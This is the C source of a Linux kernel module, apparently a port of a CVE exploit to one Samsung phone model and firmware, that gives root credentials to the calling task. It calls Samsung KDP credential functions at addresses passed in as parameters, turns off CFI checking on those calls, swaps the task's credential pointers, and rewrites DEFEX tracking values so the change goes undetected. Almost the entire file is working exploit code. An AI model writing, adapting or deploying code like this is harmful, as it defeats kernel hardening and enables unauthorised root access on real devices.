/*
 * SPDX-License-Identifier: GPL-2.0-only
 * Derived from CVE-2026-99491 (Copyright (C) 2026 woshigenm, GPL-2.0-only),
 * adapted for Linux 5.4.289-qgki on SM-G990U3 (G990U3UESOIZK2).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include <linux/sched/user.h>
#include <linux/workqueue.h>
#include <linux/completion.h>
#include <linux/rcupdate.h>
#include <linux/atomic.h>

typedef struct cred *(*prepare_ro_creds_t)(struct cred *cred, int command, u64 task);
typedef void (*kdp_assign_pgd_t)(struct task_struct *task);
typedef void (*put_cred_t)(const struct cred *cred);
typedef void (*get_task_creds_t)(struct task_struct *p, unsigned int *uid,
				 unsigned int *fsuid, unsigned int *egid,
				 unsigned short *cred_flags);
typedef int (*set_task_creds_t)(struct task_struct *p, unsigned int uid,
				unsigned int fsuid, unsigned int egid,
				unsigned short cred_flags);

static unsigned long prepare_ro_creds_addr;
static unsigned long kdp_assign_pgd_addr;
static unsigned long put_cred_addr;
static unsigned long get_task_creds_addr;
static unsigned long set_task_creds_addr;
static unsigned long real_cred_off = 0x800;
static unsigned long cred_off = 0x808;

module_param(prepare_ro_creds_addr, ulong, 0);
module_param(kdp_assign_pgd_addr, ulong, 0);
module_param(put_cred_addr, ulong, 0);
module_param(get_task_creds_addr, ulong, 0);
module_param(set_task_creds_addr, ulong, 0);
module_param(real_cred_off, ulong, 0);
module_param(cred_off, ulong, 0);

static prepare_ro_creds_t prepare_ro_creds_fn;
static kdp_assign_pgd_t kdp_assign_pgd_fn;
static put_cred_t put_cred_fn;
static get_task_creds_t get_task_creds_fn;
static set_task_creds_t set_task_creds_fn;

#if defined(CONFIG_CFI_CLANG)
#define KDP_NOCFI __attribute__((no_sanitize("cfi")))
#else
#define KDP_NOCFI
#endif

static noinline KDP_NOCFI struct cred *
kdp_call_prepare_ro_creds(prepare_ro_creds_t fn, struct cred *cred, int cmd, u64 task)
{
	struct cred *ret = fn(cred, cmd, task);

	asm volatile("" : "+r"(ret) :: "memory");
	return ret;
}

static noinline KDP_NOCFI void
kdp_call_assign_pgd(kdp_assign_pgd_t fn, struct task_struct *task)
{
	fn(task);
	asm volatile("" ::: "memory");
}

static noinline KDP_NOCFI void
kdp_call_put_cred(put_cred_t fn, const struct cred *cred)
{
	fn(cred);
	asm volatile("" ::: "memory");
}

static noinline KDP_NOCFI void
kdp_call_get_task_creds(get_task_creds_t fn, struct task_struct *p,
			unsigned int *uid, unsigned int *fsuid,
			unsigned int *egid, unsigned short *cred_flags)
{
	fn(p, uid, fsuid, egid, cred_flags);
	asm volatile("" ::: "memory");
}

static noinline KDP_NOCFI int
kdp_call_set_task_creds(set_task_creds_t fn, struct task_struct *p,
			unsigned int uid, unsigned int fsuid,
			unsigned int egid, unsigned short cred_flags)
{
	int ret = fn(p, uid, fsuid, egid, cred_flags);

	asm volatile("" : "+r"(ret) :: "memory");
	return ret;
}

static inline const struct cred *raw_get_cred(struct task_struct *t, unsigned long off)
{
	return READ_ONCE(*(const struct cred **)((char *)t + off));
}

static inline void raw_assign_cred(struct task_struct *t, unsigned long off,
				   const struct cred *cred)
{
	const struct cred **slot = (const struct cred **)((char *)t + off);

	rcu_assign_pointer(*slot, cred);
}

struct kdp_req {
	struct work_struct work;
	struct completion done;
	struct task_struct *target;
	const struct cred *old_cred;
	int result;
};

static void kdp_worker(struct work_struct *work)
{
	struct kdp_req *req = container_of(work, struct kdp_req, work);
	struct task_struct *target = req->target;
	const struct cred *old = req->old_cred;
	const struct cred *wcred, *tc, *trc;
	struct cred *rw = NULL;
	struct cred *ro;
	bool user_changed;
	int ret = -EIO;

	wcred = raw_get_cred(current, cred_off);
	if (!wcred || __kuid_val(((const struct cred *)wcred)->euid) != 0) {
		ret = -EPERM;
		goto out;
	}

	tc = raw_get_cred(target, cred_off);
	trc = raw_get_cred(target, real_cred_off);
	if (tc != old || trc != old) {
		ret = -EBUSY;
		goto out;
	}

	rw = prepare_creds();
	if (!rw) {
		ret = -ENOMEM;
		goto out;
	}

	ro = kdp_call_prepare_ro_creds(prepare_ro_creds_fn, rw, 0,
				       (u64)(unsigned long)target);
	if (!ro) {
		ret = -EIO;
		goto out_abort;
	}

	user_changed = (ro->user != old->user);
	if (user_changed)
		atomic_inc(&ro->user->processes);

	raw_assign_cred(target, real_cred_off, ro);
	raw_assign_cred(target, cred_off, ro);
	kdp_call_assign_pgd(kdp_assign_pgd_fn, target);

	if (user_changed)
		atomic_dec(&old->user->processes);

	abort_creds(rw);
	rw = NULL;

	if (put_cred_fn) {
		kdp_call_put_cred(put_cred_fn, old);
		kdp_call_put_cred(put_cred_fn, old);
	}

	ret = 0;
	goto out;

out_abort:
	abort_creds(rw);
	rw = NULL;
out:
	req->result = ret;
	complete(&req->done);
}

static int __init mod_kdp_root_init(void)
{
	struct kdp_req req;
	struct task_struct *target = current;
	const struct cred *old;

	BUILD_BUG_ON(offsetof(struct cred, uid) != 0x04);
	BUILD_BUG_ON(offsetof(struct cred, euid) != 0x14);
	BUILD_BUG_ON(offsetof(struct cred, cap_effective) != 0x38);
	BUILD_BUG_ON(offsetof(struct cred, security) != 0x78);
	BUILD_BUG_ON(offsetof(struct cred, user) != 0x80);
	BUILD_BUG_ON(offsetof(struct cred, user_ns) != 0x88);
	BUILD_BUG_ON(offsetof(struct cred, group_info) != 0x90);
	BUILD_BUG_ON(sizeof(struct cred) != 0xa8);

	if (!prepare_ro_creds_addr || !kdp_assign_pgd_addr ||
	    !real_cred_off || !cred_off)
		return -EINVAL;

	prepare_ro_creds_fn = (prepare_ro_creds_t)prepare_ro_creds_addr;
	kdp_assign_pgd_fn = (kdp_assign_pgd_t)kdp_assign_pgd_addr;
	put_cred_fn = (put_cred_t)put_cred_addr;
	get_task_creds_fn = (get_task_creds_t)get_task_creds_addr;
	set_task_creds_fn = (set_task_creds_t)set_task_creds_addr;

	old = raw_get_cred(target, real_cred_off);
	if (!old || raw_get_cred(target, cred_off) != old)
		return -EINVAL;

	req.target = target;
	req.old_cred = old;
	req.result = -EIO;
	INIT_WORK(&req.work, kdp_worker);
	init_completion(&req.done);

	if (!schedule_work(&req.work))
		return -EBUSY;

	wait_for_completion(&req.done);

	if (req.result == 0 && get_task_creds_fn && set_task_creds_fn) {
		const struct cred *nc = raw_get_cred(target, cred_off);
		unsigned int suid = 0, sfsuid = 0, segid = 0;
		unsigned short flags = 0;
		int dret;

		kdp_call_get_task_creds(get_task_creds_fn, target,
					&suid, &sfsuid, &segid, &flags);
		if (nc) {
			suid = __kuid_val(nc->euid);
			sfsuid = __kuid_val(nc->fsuid);
			segid = __kgid_val(nc->egid);
		}
		if (suid == 0 && sfsuid == 0 && segid == 0) {
			suid = 1;
			sfsuid = 1;
			segid = 1;
		}
		dret = kdp_call_set_task_creds(set_task_creds_fn, target,
					       suid, sfsuid, segid, flags);
		pr_info("mod_kdp_root: defex sync ret=%d flags=%#x stored=(%u,%u,%u)\n",
			dret, flags, suid, sfsuid, segid);
	}

	pr_info("mod_kdp_root: KDP commit result=%d\n", req.result);
	return req.result;
}

static void __exit mod_kdp_root_exit(void)
{
}

module_init(mod_kdp_root_init);
module_exit(mod_kdp_root_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("minimal Samsung KDP task-scoped root cred installer");
MODULE_AUTHOR("uhidroot-port");
